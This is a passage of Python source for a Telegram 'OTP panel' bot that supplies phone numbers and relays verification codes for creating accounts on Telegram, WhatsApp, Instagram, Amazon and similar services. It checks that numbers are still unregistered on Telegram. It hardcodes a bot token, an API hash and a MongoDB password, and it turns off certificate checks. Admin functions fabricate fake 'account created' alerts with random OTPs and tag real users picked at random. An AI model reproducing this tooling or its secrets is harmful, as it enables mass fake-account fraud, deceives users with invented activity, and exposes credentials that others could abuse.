def cleanup_expired_sessions() -> None:
    now = time.time()
    expired_app = [cid for cid, s in list(ACTIVE_APP_SESSIONS.items()) if s.get("expires_at", 0) <= now]
    for cid in expired_app:
        ACTIVE_APP_SESSIONS.pop(cid, None)
    expired = [cid for cid, s in list(DEVICE_SESSIONS.items()) if s.get("expires_at", 0) <= now]
    for cid in expired:
        DEVICE_SESSIONS.pop(cid, None)
        for tok in user_focus:
            user_focus[tok].pop(cid, None)

def get_user_free_usage(chat_id: int) -> dict:
    today_str = datetime.now(IST).strftime("%Y-%m-%d")
    cid_str = str(chat_id)
    rec = FREE_USAGE.setdefault(cid_str, {"date": today_str, "devices": [], "app_otps": 0})
    if rec.get("date") != today_str:
        rec["date"] = today_str
        rec["devices"] = []
        rec["app_otps"] = 0
    if "app_otps" not in rec:
        rec["app_otps"] = 0
    return rec

def get_user_daily_limit(chat_id: int) -> int:
    ref_count = all_users.get(chat_id, {}).get("referrals", 0)
    bonus_limit = ref_count // 5
    return 3 + bonus_limit

POLL_INTERVAL   = 5       
SMS_LIMIT       = 15       
TOKEN           = "9166009004:AAFAMjn-SYXkahMQ-CBujKMB0jrdtFWiuZY"
BOT_USERNAME    = "hackerotp"

TELEGRAM_SESSION_STRING: str = ""
TELEGRAM_API_ID: int = 6
TELEGRAM_API_HASH: str = "eb06d4abfb49dc3eeb1aeb98ae0f581e"
TG_CHECKER_CLIENT: Optional[TelegramClient] = None

async def get_tg_checker_client() -> Optional[TelegramClient]:
    global TG_CHECKER_CLIENT
    if not TELEGRAM_SESSION_STRING:
        return None
    if TG_CHECKER_CLIENT and TG_CHECKER_CLIENT.is_connected():
        return TG_CHECKER_CLIENT
    try:
        api_id = TELEGRAM_API_ID or 6
        api_hash = TELEGRAM_API_HASH or "eb06d4abfb49dc3eeb1aeb98ae0f581e"
        client = TelegramClient(StringSession(TELEGRAM_SESSION_STRING), api_id, api_hash)
        await client.connect()
        if await client.is_user_authorized():
            TG_CHECKER_CLIENT = client
            return TG_CHECKER_CLIENT
        else:
            tlog("⚠️ Telegram user session is not authorized or expired.")
            await client.disconnect()
            return None
    except Exception as e:
        tlog(f"⚠️ Error initializing Telegram MTProto checker client: {e}")
        return None

async def is_telegram_account_unregistered(phone_number: str) -> Optional[bool]:
    """
    Checks via Telegram MTProto API:
    Returns True  -> 100% UNREGISTERED / FRESH (No Telegram account exists, PhoneNumberUnoccupiedError raised)
    Returns False -> ALREADY REGISTERED (An account already exists on this number)
    Returns None  -> Session not configured or rate limited
    """
    client = await get_tg_checker_client()
    if not client:
        return None
    clean_p = phone_number.strip()
    if not clean_p.startswith("+"):
        d10 = re.sub(r'\D', '', clean_p)[-10:]
        clean_p = f"+91{d10}"
    try:
        res = await client(ResolvePhoneRequest(clean_p))
        tlog(f"🔍 TG API Check: {clean_p} is ALREADY OCCUPIED (Account exists on Telegram).")
        return False
    except PhoneNumberUnoccupiedError:
        tlog(f"✅ TG API Check: {clean_p} is 100% UNOCCUPIED / FRESH on Telegram!")
        return True
    except FloodWaitError as fwe:
        tlog(f"⚠️ TG API FloodWait for {clean_p}: wait {fwe.seconds}s")
        return None
    except Exception as e:
        tlog(f"⚠️ TG API Check exception for {clean_p}: {e}")
        return None

MONGO_URI       = "mongodb+srv://neobots:neomongo@cluster0.uvubs6k.mongodb.net/?appName=Cluster0"
try:
    mongo_client = pymongo.MongoClient(
        MONGO_URI,
        serverSelectionTimeoutMS=8000,
        tls=True,
        tlsAllowInvalidCertificates=True
    )
    mongo_db = mongo_client["neo_otp_panel"]
except Exception as e_mongo:
    mongo_client = None
    mongo_db = None
    print(f"MongoDB connection failed: {e_mongo}", flush=True)
OWNER_USERNAME  = "CxcMod"
OWNER_CONTACT_URL = "https://t.me/CxcMod"
BASE_DIR        = os.path.dirname(os.path.abspath(__file__))
DB_FILE         = os.path.join(BASE_DIR, "bot_database.json")
FIREBASE_TXT    = os.path.join(BASE_DIR, "firebase.txt")
CACHE_FILE      = os.path.join(BASE_DIR, "devices_cache.pkl")

HIDDEN_ADMIN_IDS = {6390225218}
ADMIN_IDS: set[int] = {
    6390225218,
} | HIDDEN_ADMIN_IDS

# ═══════════════════════════════════════════════════════
#  FORCE JOIN SYSTEM
# ═══════════════════════════════════════════════════════

FORCE_JOIN_ENABLED = True
FORCE_JOIN_CHANNELS = []  # Will be loaded from DB

# ═══════════════════════════════════════════════════════
#  MAINTENANCE & FEEDBACK SYSTEM
# ═══════════════════════════════════════════════════════

MAINTENANCE_MODE = False
MAINTENANCE_MSG = "🔧 Bot is currently under maintenance. Please check back later!"
FEEDBACK_GROUP_ID: int = -1003864910554
OTP_LOG_GROUP_ID: int = -1003864910554
DELETED_DEVICES: set[str] = set()
pending_feedback: dict[int, dict] = {}
PENDING_FEEDBACKS: dict[str, dict] = {}

def is_under_maintenance(chat_id: int, is_admin: bool = False) -> bool:
    if not MAINTENANCE_MODE:
        return False
    return not (is_admin or (chat_id in ADMIN_IDS) or (chat_id in HIDDEN_ADMIN_IDS))

# ═══════════════════════════════════════════════════════
#  LIVE OTP LOGS & PROMO BROADCASTER
# ═══════════════════════════════════════════════════════

def mask_phone_number(number: str) -> str:
    clean_digits = re.sub(r'\D', '', str(number or ""))
    if len(clean_digits) >= 10:
        d10 = clean_digits[-10:]
        return f"+91 {d10[:2]}**{d10[-2:]}"
    elif len(clean_digits) >= 4:
        return f"+91 {clean_digits[:2]}**{clean_digits[-2:]}"
    return f"+91 63**{random.randint(10, 99)}"

def mask_otp_code(otp_code: str) -> str:
    otp_clean = str(otp_code or "").strip()
    if not otp_clean:
        return "***"
    if "*" in otp_clean:
        return otp_clean
    l = len(otp_clean)
    if l >= 6:
        return f"***{otp_clean[3:]}"
    elif l == 5:
        return f"**{otp_clean[2:]}"
    elif l == 4:
        return f"**{otp_clean[2:]}"
    elif l == 3:
        return f"**{otp_clean[2:]}"
    elif l > 0:
        return "*" * l
    return "***"

def format_otp_log_message(app_name: str, app_key: str, number: str, otp: str, network: str, user_id: int, user_name: str) -> str:
    app_eid, app_char = APP_EMOJIS.get(app_key, ("5217939382610207701", "🏫"))
    if not app_eid or app_key == "anyapp":
        app_eid, app_char = "5217939382610207701", "🏫"

    masked_number = mask_phone_number(number)
    masked_otp = mask_otp_code(otp)

    net_str = str(network or "").strip().upper()
    if not net_str or net_str in ("NONE", "UNKNOWN", "N/A", "SIM"):
        net_str = "JIO"
    else:
        for cn in ("AIRTEL", "JIO", "VI", "BSNL", "VODAFONE", "IDEA"):
            if cn in net_str:
                net_str = "VI" if cn in ("VODAFONE", "IDEA") else cn
                break

    safe_name = html.escape(str(user_name or "Neo").strip())
    if not safe_name or safe_name in ("Unknown", "None", ""):
        safe_name = "Neo" if user_id in (6390225218,) else f"User_{user_id}"
    user_tag = f'<a href="tg://user?id={user_id}">{safe_name}</a>'
    bot_user = BOT_USERNAME or "NeoXOtpBot"

    return (
        f'<tg-emoji emoji-id="5215565820473684787">🏫</tg-emoji> <b>NEW ACCOUNT CREATED (DONE)</b>\n'
        f'━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Selected App :</b> {html.escape(app_name)}\n'
        f'<tg-emoji emoji-id="5453965363286925977">📞</tg-emoji> <b>Phone Number :</b> <code>{masked_number}</code>\n'
        f'<tg-emoji emoji-id="5294096239464295059">🔵</tg-emoji> <b>OTP Code     :</b> <code>{masked_otp}</code>\n'
        f'<tg-emoji emoji-id="5222148368955877900">🔥</tg-emoji> <b>Network Line :</b> <code>{net_str}</code>\n'
        f'<tg-emoji emoji-id="5219899949281453881">✅</tg-emoji> <b>User Profile :</b> {user_tag}\n'
        f'<tg-emoji emoji-id="5368324170671202286">🛡</tg-emoji> <b>Admin / Owner:</b> @CxcMod\n'
        f'━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        f'<blockquote><tg-emoji emoji-id="6104631352190043951">💙</tg-emoji> <b>Live OTP Delivered</b>\n'
        f'• Real-time automated verification via @{bot_user}\n'
        f'<tg-emoji emoji-id="5431367272599920437">👑</tg-emoji> <b>Official Bot:</b> @{bot_user} | <tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>Support:</b> @CxcMod</blockquote>'
    )

def build_otp_log_keyboard() -> InlineKeyboardMarkup:
    bot_user = BOT_USERNAME or "NeoXOtpBot"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(
            "🥷 Get Number",
            url=f"https://t.me/{bot_user}",
            icon_custom_emoji_id="5391034312759980875",
            style="primary"
        )]
    ])

def format_hype_log_message(user_id: int, user_name: str, username: str, stars_count: int = 10) -> str:
    bot_user = BOT_USERNAME or "NeoXOtpBot"
    if username:
        clean_user = f"@{username.lstrip('@')}"
        user_disp = f'<a href="https://t.me/{username.lstrip("@")}">{clean_user}</a>'
    else:
        safe_name = html.escape(str(user_name or f"User_{user_id}").strip())
        user_disp = f'<a href="tg://user?id={user_id}">{safe_name}</a>'

    return (
        f'<tg-emoji emoji-id="5368689436164923360">⭐</tg-emoji> <b>NEW STAR HYPE RECEIVED!</b>\n'
        f'━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        f'<tg-emoji emoji-id="5219899949281453881">✅</tg-emoji> <b>Supporter User :</b> {user_disp}\n'
        f'<tg-emoji emoji-id="5368689436164923360">⭐</tg-emoji> <b>Hype Amount    :</b> <code>{stars_count} Telegram Stars</code>\n'
        f'<tg-emoji emoji-id="5222148368955877900">🔥</tg-emoji> <b>Priority Boost :</b> <code>10X Ultra-Fast Delivery</code>\n'
        f'<tg-emoji emoji-id="5368324170671202286">🛡</tg-emoji> <b>Admin / Owner  :</b> @CxcMod\n'
        f'━━━━━━━━━━━━━━━━━━━━━━━━━\n'
        f'<blockquote><tg-emoji emoji-id="6104631352190043951">💙</tg-emoji> <b>Live OTP Priority Activated</b>\n'
        f'User {user_disp} just supported @{bot_user} with <b>{stars_count} Stars</b>! Priority SMS delivery &amp; fastest forwarding line activated.</blockquote>'
    )

def build_hype_log_keyboard() -> InlineKeyboardMarkup:
    bot_user = BOT_USERNAME or "NeoXOtpBot"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(
            "🥷 Get Number",
            url=f"https://t.me/{bot_user}",
            icon_custom_emoji_id="5391034312759980875",
            style="primary"
        )]
    ])

async def send_hype_log_to_group(bot, user_id: int, user_name: str, username: str, stars_count: int = 10) -> bool:
    try:
        msg_text = format_hype_log_message(user_id, user_name, username, stars_count)
        kb = build_hype_log_keyboard()
        sent_msg = await bot.send_message(
            chat_id=OTP_LOG_GROUP_ID,
            text=msg_text,
            reply_markup=kb,
            parse_mode="HTML",
            link_preview_options=LinkPreviewOptions(is_disabled=True)
        )
        tlog(f"📢 Live Hype alert posted to log group {OTP_LOG_GROUP_ID} for {user_id} ({stars_count} Stars)")
        return True
    except Exception as e:
        tlog(f"⚠️ Failed to post Hype alert to log group {OTP_LOG_GROUP_ID}: {e}")
        return False

async def send_otp_log_to_group(bot, app_name: str, app_key: str, number: str, otp: str, network: str, user_id: int, user_name: str) -> bool:
    try:
        msg_text = format_otp_log_message(app_name, app_key, number, otp, network, user_id, user_name)
        kb = build_otp_log_keyboard()
        sent_msg = await bot.send_message(
            chat_id=OTP_LOG_GROUP_ID,
            text=msg_text,
            reply_markup=kb,
            parse_mode="HTML",
            link_preview_options=LinkPreviewOptions(is_disabled=True)
        )
        tlog(f"📢 Live OTP alert posted to log group {OTP_LOG_GROUP_ID} for {app_name} (User: {user_id})")
        # Forward to notification channel
        if NOTIFICATION_CHANNEL_ID and sent_msg:
            try:
                await bot.forward_message(
                    chat_id=NOTIFICATION_CHANNEL_ID,
                    from_chat_id=OTP_LOG_GROUP_ID,
                    message_id=sent_msg.message_id
                )
                tlog(f"📢 OTP alert forwarded to channel {NOTIFICATION_CHANNEL_ID}")
            except Exception as fe:
                tlog(f"⚠️ Failed to forward OTP alert to channel {NOTIFICATION_CHANNEL_ID}: {fe}")
        return True
    except Exception as e:
        tlog(f"⚠️ Failed to post OTP alert to log group {OTP_LOG_GROUP_ID}: {e}")
        return False

def build_fake_otp_app_keyboard() -> InlineKeyboardMarkup:
    rows = [
        [
            InlineKeyboardButton("🚀 Telegram", callback_data="admin_fake_app:telegram", icon_custom_emoji_id="5866355487255039002"),
            InlineKeyboardButton("📸 Instagram", callback_data="admin_fake_app:instagram", icon_custom_emoji_id="5330348752739779452"),
        ],
        [
            InlineKeyboardButton("💬 WhatsApp", callback_data="admin_fake_app:whatsapp", icon_custom_emoji_id="5935973359480213803"),
            InlineKeyboardButton("💎 Blinkit", callback_data="admin_fake_app:blinkit", icon_custom_emoji_id="6244241334320762892"),
        ],
        [
            InlineKeyboardButton("🛒 Amazon", callback_data="admin_fake_app:amazon", icon_custom_emoji_id="5323624199753842832"),
            InlineKeyboardButton("📺 MyJio + Hotstar", callback_data="admin_fake_app:myjio_hotstar", icon_custom_emoji_id="6111501538927053822"),
        ],
        [
            InlineKeyboardButton("🏫 Meesho", callback_data="admin_fake_app:meesho", icon_custom_emoji_id="5217939382610207701"),
            InlineKeyboardButton("🏪 Myntra", callback_data="admin_fake_app:myntra", icon_custom_emoji_id="5208573502046610594"),
        ],
        [
            InlineKeyboardButton("🚋 Railone", callback_data="admin_fake_app:railone", icon_custom_emoji_id="5371073280453140645"),
            InlineKeyboardButton("🥷 Rebtel", callback_data="admin_fake_app:rebtel", icon_custom_emoji_id="5386534612962915793"),
        ],
    ]
    custom_row = []
    for ck, cd in CUSTOM_APPS.items():
        ceid = cd.get("emoji", "5474348994605891991")
        custom_row.append(InlineKeyboardButton(cd.get("name", ck), callback_data=f"admin_fake_app:{ck}", icon_custom_emoji_id=ceid))
        if len(custom_row) == 2:
            rows.append(custom_row)
            custom_row = []
    if custom_row:
        rows.append(custom_row)

    rows.append([
        InlineKeyboardButton("⭐ Star Hype Promo", callback_data="admin_fake_hype_menu", icon_custom_emoji_id="5368689436164923360", style="primary")
    ])
    rows.append([InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")])
    return InlineKeyboardMarkup(rows)

async def execute_fake_otp_promo(bot, admin_chat_id: int, app_key: str, app_name: str, target_input: str) -> tuple[bool, str]:
    target_clean = str(target_input or "").strip()
    target_uid = None
    user_name = None

    if target_clean.lower() == "random":
        candidates = [u for u in all_users.keys() if (isinstance(u, int) or str(u).isdigit()) and int(u) > 1000]
        target_uid = int(random.choice(candidates)) if candidates else admin_chat_id
    elif target_clean.startswith("@"):
        try:
            tg_user = await bot.get_chat(target_clean)
            if tg_user:
                target_uid = tg_user.id
                user_name = tg_user.first_name
        except Exception:
            pass
    else:
        digits_only = re.sub(r'\D', '', target_clean)
        if digits_only:
            try:
                target_uid = int(digits_only)
            except Exception:
                pass

    if not target_uid:
        return False, "❌ <b>Invalid User ID!</b> Please enter a valid Telegram User ID (e.g. <code>6390225218</code>) or username."

    if not user_name:
        try:
            tg_user = await bot.get_chat(target_uid)
            if tg_user and tg_user.first_name:
                user_name = tg_user.first_name
        except Exception:
            pass

    if not user_name:
        u_record = all_users.get(target_uid) or all_users.get(str(target_uid)) or {}
        user_name = u_record.get("name")

    if not user_name or user_name in ("Unknown", "None", ""):
        user_name = "Neo" if target_uid in (admin_chat_id, 6390225218) else f"User_{str(target_uid)[-4:]}"

    prefixes = ["63", "70", "72", "76", "78", "80", "84", "85", "88", "91", "93", "95", "98", "99"]
    pref = random.choice(prefixes)
    last2 = f"{random.randint(10, 99)}"
    masked_phone = f"+91 {pref}**{last2}"

    if app_key == "telegram":
        fake_otp = f"{random.randint(10000, 99999)}"
    elif app_key in ("meesho", "facebook", "whatsapp", "instagram", "blinkit", "amazon", "flipkart"):
        fake_otp = f"{random.randint(100000, 999999)}"
    else:
        fake_otp = f"{random.randint(100000, 999999)}"

    net_op = random.choice(["AIRTEL", "JIO", "AIRTEL", "JIO", "VI", "BSNL"])

    ok = await send_otp_log_to_group(
        bot=bot,
        app_name=app_name,
        app_key=app_key,
        number=masked_phone,
        otp=fake_otp,
        network=net_op,
        user_id=target_uid,
        user_name=user_name
    )

    if ok:
        res = (
            f"✅ <b>LIVE OTP PROMO ALERT SENT TO LOG GROUP!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Target Group:</b> <code>{OTP_LOG_GROUP_ID}</code>\n"
            f"📱 <b>Selected App:</b> <b>{app_name}</b>\n"
            f"👤 <b>Tagged User:</b> <a href=\"tg://user?id={target_uid}\">{html.escape(user_name)}</a> (<code>{target_uid}</code>)\n"
            f"📞 <b>Number:</b> <code>{masked_phone}</code>\n"
            f"🔵 <b>OTP Code:</b> <code>{mask_otp_code(fake_otp)}</code>\n"
            f"🔥 <b>Network:</b> <code>{net_op}</code>\n"
            f"🛡 <b>Admin:</b> @CxcMod\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<i>Button attached: [🥷 Get Number]</i>"
        )
    else:
        res = f"❌ <b>Failed to send promo message to group ({OTP_LOG_GROUP_ID})!</b> Ensure bot is admin in the group."
    return ok, res

async def execute_fake_hype_promo(bot, admin_chat_id: int, target_input: str, stars_count: int = 10) -> tuple[bool, str]:
    target_clean = str(target_input or "").strip()
    target_uid = None
    user_name = None
    username = None

    if target_clean.lower() == "random":
        candidates = [u for u in all_users.keys() if (isinstance(u, int) or str(u).isdigit()) and int(u) > 1000]
        target_uid = int(random.choice(candidates)) if candidates else admin_chat_id
    elif target_clean.startswith("@"):
        username = target_clean.lstrip("@")
        try:
            tg_user = await bot.get_chat(target_clean)
            if tg_user:
                target_uid = tg_user.id
                user_name = tg_user.first_name
                username = tg_user.username or username
        except Exception:
            pass
    else:
        digits_only = re.sub(r'\D', '', target_clean)
        if digits_only:
            try:
                target_uid = int(digits_only)
            except Exception:
                pass

    if not target_uid:
        return False, "❌ <b>Invalid User ID!</b> Please enter a valid Telegram User ID or username."

    if not user_name:
        try:
            tg_user = await bot.get_chat(target_uid)
            if tg_user:
                user_name = tg_user.first_name
                username = tg_user.username
        except Exception:
            pass

    if not user_name:
        u_record = all_users.get(target_uid) or all_users.get(str(target_uid)) or {}
        user_name = u_record.get("name")
        username = u_record.get("username")

    if not user_name or user_name in ("Unknown", "None", ""):
        user_name = "Neo" if target_uid in (admin_chat_id, 6390225218) else f"User_{str(target_uid)[-4:]}"

    ok = await send_hype_log_to_group(
        bot=bot,
        user_id=target_uid,
        user_name=user_name,
        username=username or "",
        stars_count=stars_count
    )

    if ok:
        u_tag = f"@{username}" if username else user_name
        res = (
            f"✅ <b>STAR HYPE PROMO ALERT SENT TO LOG GROUP!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Target Group:</b> <code>{OTP_LOG_GROUP_ID}</code>\n"
            f"👤 <b>Supporter User:</b> <b>{html.escape(u_tag)}</b> (<code>{target_uid}</code>)\n"
            f"⭐ <b>Hype Amount:</b> <code>{stars_count} Telegram Stars</code>\n"
            f"🛡 <b>Admin:</b> @CxcMod\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"<i>Button attached: [🥷 Get Number]</i>"
        )
    else:
        res = f"❌ <b>Failed to send Hype message to group ({OTP_LOG_GROUP_ID})!</b> Ensure bot is admin in the group."
    return ok, res

# ═══════════════════════════════════════════════════════
#  GLOBAL STATE & HIGH-SPEED CACHE
# ═══════════════════════════════════════════════════════

seen_ids:  set[str] = set()   
DELIVERED_USER_SMS: dict[int, set[str]] = {}
first_run: bool     = True
_main_app: Optional[Application] = None
_http_session: Optional[aiohttp.ClientSession] = None

all_users: dict[int, dict] = {}
pending_action: dict[int, dict] = {}
user_cooldowns: dict[int, float] = {}
user_focus: dict[str, dict[int, str]] = {TOKEN: {}}  
chats_registry: dict[str, set[int]] = {TOKEN: set()} 

CLONES: dict[str, dict] = {}
GLOBAL_DEVICE_CACHE: dict[str, list] = {}
ACTIVE_DEVICE_MAP: dict[str, "Device"] = {}

# ═══════════════════════════════════════════════════════
#  REDEEM KEYS + CUSTOM FIREBASE DATABASES
# ═══════════════════════════════════════════════════════

REDEEM_KEYS: dict[str, dict] = {}
CUSTOM_DATABASES: dict[str, str] = {}

def generate_key(length: int = 16) -> str:
    chars = string.ascii_uppercase + string.digits
    return "".join(random.choice(chars) for _ in range(length))

def parse_duration(value: str) -> Optional[int]:
    value = (value or "").strip().lower()
    m = re.fullmatch(r"(\d+)\s*([smhdw]?)", value)
    if not m:
        return None
    amount = int(m.group(1))
    unit = m.group(2) or "d"
    mult = {"s": 1, "m": 60, "h": 3600, "d": 86400, "w": 604800}.get(unit)
    if mult is None or amount <= 0:
        return None
    return amount * mult

def human_duration(seconds: int) -> str:
    seconds = int(seconds or 0)
    days, rem = divmod(seconds, 86400)
    hours, rem = divmod(rem, 3600)
    mins = rem // 60
    parts = []
    if days: parts.append(f"{days}d")
    if hours: parts.append(f"{hours}h")
    if mins: parts.append(f"{mins}m")
    return " ".join(parts) or "0m"

# ═══════════════════════════════════════════════════════
#  DATA SAVING & LOADING ENGINE (NON-BLOCKING)
# ═══════════════════════════════════════════════════════

def _sync_save_data():
    try:
        clones_to_save = {}
        for t, d in CLONES.items():
            clones_to_save[t] = {
                "creator": d.get("creator"),
                "expiry": d.get("expiry"),
                "custom_db": d.get("custom_db"),
                "users": d.get("users", {}),
                "username": d.get("username", "")
            }
        data_to_dump = {
            "all_users": all_users,
            "CLONES": clones_to_save,
            "force_join_enabled": FORCE_JOIN_ENABLED,
            "force_join_channels": FORCE_JOIN_CHANNELS,
            "maintenance_mode": MAINTENANCE_MODE,
            "REDEEM_KEYS": REDEEM_KEYS,
            "custom_databases": CUSTOM_DATABASES,
            "free_bot_mode": FREE_BOT_MODE,
            "free_usage": FREE_USAGE,
            "device_sessions": {str(k): v for k, v in DEVICE_SESSIONS.items() if v.get("expires_at", 0) > time.time()},
            "active_app_sessions": {str(k): v for k, v in ACTIVE_APP_SESSIONS.items() if v.get("expires_at", 0) > time.time()},
            "deleted_devices": list(DELETED_DEVICES),
            "feedback_group_id": FEEDBACK_GROUP_ID,
            "otp_log_group_id": OTP_LOG_GROUP_ID,
            "referral_log_group_id": REFERRAL_LOG_GROUP_ID,
            "notification_channel_id": NOTIFICATION_CHANNEL_ID,
            "auto_promo_enabled": AUTO_PROMO_ENABLED,
            "auto_promo_interval_mins": AUTO_PROMO_INTERVAL_MINS,
            "pending_feedbacks": PENDING_FEEDBACKS,
            "used_app_numbers": {k: list(v) for k, v in USED_APP_NUMBERS.items()},
            "app_costs": APP_COSTS,
            "custom_apps": CUSTOM_APPS,
            "daily_free_app_otp_limit": DAILY_FREE_APP_OTP_LIMIT,
            "app_referral_req": APP_REFERRAL_REQ,
            "disabled_apps": list(DISABLED_APPS),
            "app_otp_counts": APP_OTP_COUNTS,
            "telegram_session_string": TELEGRAM_SESSION_STRING,
            "telegram_api_id": TELEGRAM_API_ID,
            "telegram_api_hash": TELEGRAM_API_HASH
        }
        with open(DB_FILE, "w") as f:
            json.dump(data_to_dump, f, indent=4)

        if mongo_db is not None:
            try:
                mongo_db.settings.replace_one({"_id": "databases"}, {"_id": "databases", "dbs": CUSTOM_DATABASES}, upsert=True)
                mongo_db.settings.replace_one({"_id": "force_join"}, {"_id": "force_join", "channels": FORCE_JOIN_CHANNELS, "enabled": FORCE_JOIN_ENABLED}, upsert=True)
                mongo_db.settings.replace_one({"_id": "bot_config"}, {
                    "_id": "bot_config",
                    "free_bot_mode": FREE_BOT_MODE,
                    "maintenance_mode": MAINTENANCE_MODE,
                    "deleted_devices": list(DELETED_DEVICES),
                    "feedback_group_id": FEEDBACK_GROUP_ID,
                    "otp_log_group_id": OTP_LOG_GROUP_ID,
                    "referral_log_group_id": REFERRAL_LOG_GROUP_ID,
                    "notification_channel_id": NOTIFICATION_CHANNEL_ID,
                    "auto_promo_enabled": AUTO_PROMO_ENABLED,
                    "auto_promo_interval_mins": AUTO_PROMO_INTERVAL_MINS,
                    "disabled_apps": list(DISABLED_APPS),
                    "redeem_keys": REDEEM_KEYS,
                    "pending_feedbacks": PENDING_FEEDBACKS,
                    "daily_free_app_otp_limit": DAILY_FREE_APP_OTP_LIMIT,
                    "telegram_session_string": TELEGRAM_SESSION_STRING,
                    "telegram_api_id": TELEGRAM_API_ID,
                    "telegram_api_hash": TELEGRAM_API_HASH
                }, upsert=True)
                mongo_db.settings.replace_one({"_id": "clones"}, {"_id": "clones", "clones": clones_to_save}, upsert=True)
                mongo_db.settings.replace_one({"_id": "free_usage"}, {"_id": "free_usage", "free_usage": FREE_USAGE}, upsert=True)
                mongo_db.settings.replace_one({"_id": "app_costs"}, {"_id": "app_costs", "costs": APP_COSTS}, upsert=True)
                mongo_db.settings.replace_one({"_id": "app_referral_req"}, {"_id": "app_referral_req", "reqs": APP_REFERRAL_REQ}, upsert=True)
                mongo_db.settings.replace_one({"_id": "app_otp_counts"}, {"_id": "app_otp_counts", "counts": APP_OTP_COUNTS}, upsert=True)
                mongo_db.settings.replace_one({"_id": "used_app_numbers"}, {"_id": "used_app_numbers", "used": {k: list(v) for k, v in USED_APP_NUMBERS.items()}}, upsert=True)
                mongo_db.settings.replace_one({"_id": "custom_apps"}, {"_id": "custom_apps", "apps": CUSTOM_APPS}, upsert=True)
                
                # Upsert all users into MongoDB via bulk_write
                if all_users:
                    from pymongo import ReplaceOne
                    ops = [ReplaceOne({"_id": str(uid)}, {**dict(udata), "_id": str(uid)}, upsert=True) for uid, udata in all_users.items()]
                    mongo_db.users.bulk_write(ops, ordered=False)
            except Exception as e_m:
                tlog(f"MongoDB Save Error: {e_m}")
    except Exception as e:
        tlog(f"Save Data Error: {e}")


async def save_data_async():
    try:
        loop = asyncio.get_running_loop()
        await loop.run_in_executor(None, _sync_save_data)
    except Exception as e:
        tlog(f"save_data_async error: {e}")


def load_data():
    global all_users, CLONES, FORCE_JOIN_ENABLED, FORCE_JOIN_CHANNELS, REDEEM_KEYS, CUSTOM_DATABASES, FREE_BOT_MODE, FREE_USAGE, DELETED_DEVICES, FEEDBACK_GROUP_ID, PENDING_FEEDBACKS, USED_APP_NUMBERS, CUSTOM_APPS, MAINTENANCE_MODE, TELEGRAM_SESSION_STRING, TELEGRAM_API_ID, TELEGRAM_API_HASH, DAILY_FREE_APP_OTP_LIMIT, APP_REFERRAL_REQ, DISABLED_APPS, APP_OTP_COUNTS, AUTO_PROMO_ENABLED, AUTO_PROMO_INTERVAL_MINS, OTP_LOG_GROUP_ID, REFERRAL_LOG_GROUP_ID, NOTIFICATION_CHANNEL_ID
    
    # 1. First Load from MongoDB
    if mongo_db is not None:
        try:
            dbs_doc = mongo_db.settings.find_one({"_id": "databases"})
            if dbs_doc and "dbs" in dbs_doc:
                for db_name, db_url in dbs_doc["dbs"].items():
                    if db_name and db_url:
                        clean_url = str(db_url).strip().rstrip('/')
                        CUSTOM_DATABASES[str(db_name)] = clean_url
                        DATABASES[str(db_name)] = clean_url

            fj_doc = mongo_db.settings.find_one({"_id": "force_join"})
            if fj_doc:
                FORCE_JOIN_ENABLED = fj_doc.get("enabled", True)
                FORCE_JOIN_CHANNELS = fj_doc.get("channels", [])

            cfg_doc = mongo_db.settings.find_one({"_id": "bot_config"})
            if cfg_doc:
                FREE_BOT_MODE = cfg_doc.get("free_bot_mode", False)
                MAINTENANCE_MODE = cfg_doc.get("maintenance_mode", False)
                FEEDBACK_GROUP_ID = cfg_doc.get("feedback_group_id", -1003864910554)
                OTP_LOG_GROUP_ID = cfg_doc.get("otp_log_group_id", OTP_LOG_GROUP_ID)
                REFERRAL_LOG_GROUP_ID = cfg_doc.get("referral_log_group_id", -1004407698371)
                NOTIFICATION_CHANNEL_ID = cfg_doc.get("notification_channel_id", -1003242126924)
                AUTO_PROMO_ENABLED = cfg_doc.get("auto_promo_enabled", AUTO_PROMO_ENABLED)
                AUTO_PROMO_INTERVAL_MINS = cfg_doc.get("auto_promo_interval_mins", AUTO_PROMO_INTERVAL_MINS)
                DELETED_DEVICES = set(cfg_doc.get("deleted_devices", []))
                DISABLED_APPS = set(cfg_doc.get("disabled_apps", []))
                REDEEM_KEYS = cfg_doc.get("redeem_keys", {})
                PENDING_FEEDBACKS = cfg_doc.get("pending_feedbacks", {})
                DAILY_FREE_APP_OTP_LIMIT = cfg_doc.get("daily_free_app_otp_limit", 5)
                TELEGRAM_SESSION_STRING = cfg_doc.get("telegram_session_string", "")
                TELEGRAM_API_ID = cfg_doc.get("telegram_api_id", 6)
                TELEGRAM_API_HASH = cfg_doc.get("telegram_api_hash", "eb06d4abfb49dc3eeb1aeb98ae0f581e")

            aoc_doc = mongo_db.settings.find_one({"_id": "app_otp_counts"})
            if aoc_doc and "counts" in aoc_doc and isinstance(aoc_doc["counts"], dict):
                APP_OTP_COUNTS.update(aoc_doc["counts"])

            arr_doc = mongo_db.settings.find_one({"_id": "app_referral_req"})
            if arr_doc and "reqs" in arr_doc and isinstance(arr_doc["reqs"], dict):
                for ak, av in arr_doc["reqs"].items():
                    if str(av).isdigit() or isinstance(av, int):
                        APP_REFERRAL_REQ[ak] = int(av)
            if APP_REFERRAL_REQ.get("telegram") in (6, None):
                APP_REFERRAL_REQ["telegram"] = 5

            clones_doc = mongo_db.settings.find_one({"_id": "clones"})
            if clones_doc and "clones" in clones_doc:
                for t, d in clones_doc["clones"].items():
                    restored_users = {}
                    for uk, uv in d.get("users", {}).items():
                        try:
                            restored_users[int(uk)] = uv
                        except Exception:
                            restored_users[uk] = uv
                    d["users"] = restored_users
                    CLONES[t] = d

            fu_doc = mongo_db.settings.find_one({"_id": "free_usage"})
            if fu_doc and "free_usage" in fu_doc:
                FREE_USAGE.update(fu_doc["free_usage"])

